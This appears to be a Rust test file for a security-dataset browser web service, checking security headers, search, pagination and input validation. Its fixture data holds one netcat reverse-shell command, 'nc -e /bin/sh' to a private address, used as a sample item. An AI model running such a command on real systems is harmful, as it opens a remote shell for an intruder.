use axum::{
    body::Body,
    http::{header, Request, StatusCode},
};
use hacz_datasets_browser::{
    build_router,
    models::{RawDataset, RawDatasetsFile, RawItem, RawSourceInfo},
    search::SearchEngine,
};
use http_body_util::BodyExt;
use serde_json::Value;
use std::collections::HashMap;
use std::sync::Arc;
use tower::ServiceExt;

fn test_router() -> axum::Router {
    let raw = RawDatasetsFile {
        generated_at: "2026-12-30T00:00:00Z".into(),
        categories: vec!["red_team".into(), "blue_team".into(), "general".into()],
        category_labels: HashMap::new(),
        datasets: vec![
            RawDataset {
                id: "mitre-attack-en".into(),
                name: "mitre-attack-en".into(),
                path: "mitre-attack-en".into(),
                category: "blue_team".into(),
                description: "MITRE ATT&CK techniques and detection guidance".into(),
                readme: None,
                item_count: 2,
                items: vec![
                    RawItem {
                        t: "T1059 Command and Scripting Interpreter".into(),
                        f: Some(vec![
                            (serde_json::json!("tactic"), serde_json::json!("Execution")),
                            (serde_json::json!("platform"), serde_json::json!("Linux, Windows")),
                        ]),
                        b: None,
                    },
                    RawItem {
                        t: "T1003 OS Credential Dumping".into(),
                        f: Some(vec![(serde_json::json!("tactic"), serde_json::json!("Credential Access"))]),
                        b: None,
                    },
                ],
            },
            RawDataset {
                id: "reverse-shells".into(),
                name: "Reverse_Shell_Payloads_Dataset".into(),
                path: "Reverse_Shell_Payloads_Dataset".into(),
                category: "red_team".into(),
                description: "Offensive reverse shell payloads".into(),
                readme: None,
                item_count: 1,
                items: vec![RawItem {
                    t: "Netcat Reverse Shell".into(),
                    f: None,
                    b: Some("nc -e /bin/sh 10.0.0.1 4444".into()),
                }],
            },
        ],
    };

    let mut sources = HashMap::new();
    sources.insert(
        "mitre-attack-en".into(),
        RawSourceInfo {
            url: Some("https://huggingface.co/datasets/AYI-NEDJIMI/mitre-attack-en".into()),
            search_url: None,
            author: Some("AYI-NEDJIMI".into()),
            license: Some("apache-2.0".into()),
            verified: true,
        },
    );

    let engine = Arc::new(SearchEngine::from_raw(raw, sources, HashMap::new()));
    build_router(engine)
}

#[tokio::test]
async fn test_index_and_security_headers() {
    let app = test_router();
    let res = app
        .oneshot(Request::builder().uri("/").body(Body::empty()).unwrap())
        .await
        .unwrap();

    assert_eq!(res.status(), StatusCode::OK);
    let headers = res.headers();
    assert!(headers.get(header::CONTENT_SECURITY_POLICY).is_some());
    assert_eq!(
        headers.get(header::X_CONTENT_TYPE_OPTIONS).unwrap(),
        "nosniff"
    );
    assert_eq!(headers.get(header::X_FRAME_OPTIONS).unwrap(), "DENY");
    assert!(headers.get(header::STRICT_TRANSPORT_SECURITY).is_some());
    assert!(headers.get("permissions-policy").is_some());
    assert!(headers.get("cross-origin-opener-policy").is_some());

    let body = res.into_body().collect().await.unwrap().to_bytes();
    let html = String::from_utf8(body.to_vec()).unwrap();
    assert!(html.contains("HACZ"));
}

#[tokio::test]
async fn test_healthz_and_meta() {
    let app = test_router();

    let res = app
        .clone()
        .oneshot(Request::builder().uri("/healthz").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(res.status(), StatusCode::OK);
    let body: Value = serde_json::from_slice(&res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(body["status"], "ok");
    assert_eq!(body["datasets"], 2);
    assert_eq!(body["items"], 3);

    let meta_res = app
        .oneshot(Request::builder().uri("/api/meta").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(meta_res.status(), StatusCode::OK);
    let meta: Value = serde_json::from_slice(&meta_res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(meta["verifiedSources"], 1);
    assert_eq!(meta["totalDatasets"], 2);
}

#[tokio::test]
async fn test_search_endpoint_fuzzy_and_pagination() {
    let app = test_router();
    let res = app
        .oneshot(
            Request::builder()
                .uri("/api/search?q=credential&category=blue_team&limit=1&offset=0")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(res.status(), StatusCode::OK);
    let json: Value = serde_json::from_slice(&res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(json["totalItems"], 1);
    assert_eq!(json["items"][0]["datasetId"], "mitre-attack-en");
    assert!(!json["items"][0]["titleHighlights"].as_array().unwrap().is_empty());
}

#[tokio::test]
async fn test_dataset_items_and_validation() {
    let app = test_router();

    // Valid dataset
    let ok_res = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/datasets/mitre-attack-en/items?q=T1059")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ok_res.status(), StatusCode::OK);
    let ok_json: Value = serde_json::from_slice(&ok_res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(ok_json["totalItems"], 1);
    assert_eq!(ok_json["dataset"]["source"]["license"], "apache-2.0");

    // Unknown dataset -> 404
    let not_found = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/datasets/nonexistent/items")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(not_found.status(), StatusCode::NOT_FOUND);

    // Invalid id characters -> 400
    let bad_req = app
        .oneshot(
            Request::builder()
                .uri("/api/datasets/bad%20id!/items")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(bad_req.status(), StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn test_sources_endpoint() {
    let app = test_router();
    let res = app
        .oneshot(Request::builder().uri("/api/sources").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(res.status(), StatusCode::OK);
    let json: Value = serde_json::from_slice(&res.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(json["totalDatasets"], 2);
    assert_eq!(json["verifiedCount"], 1);
}
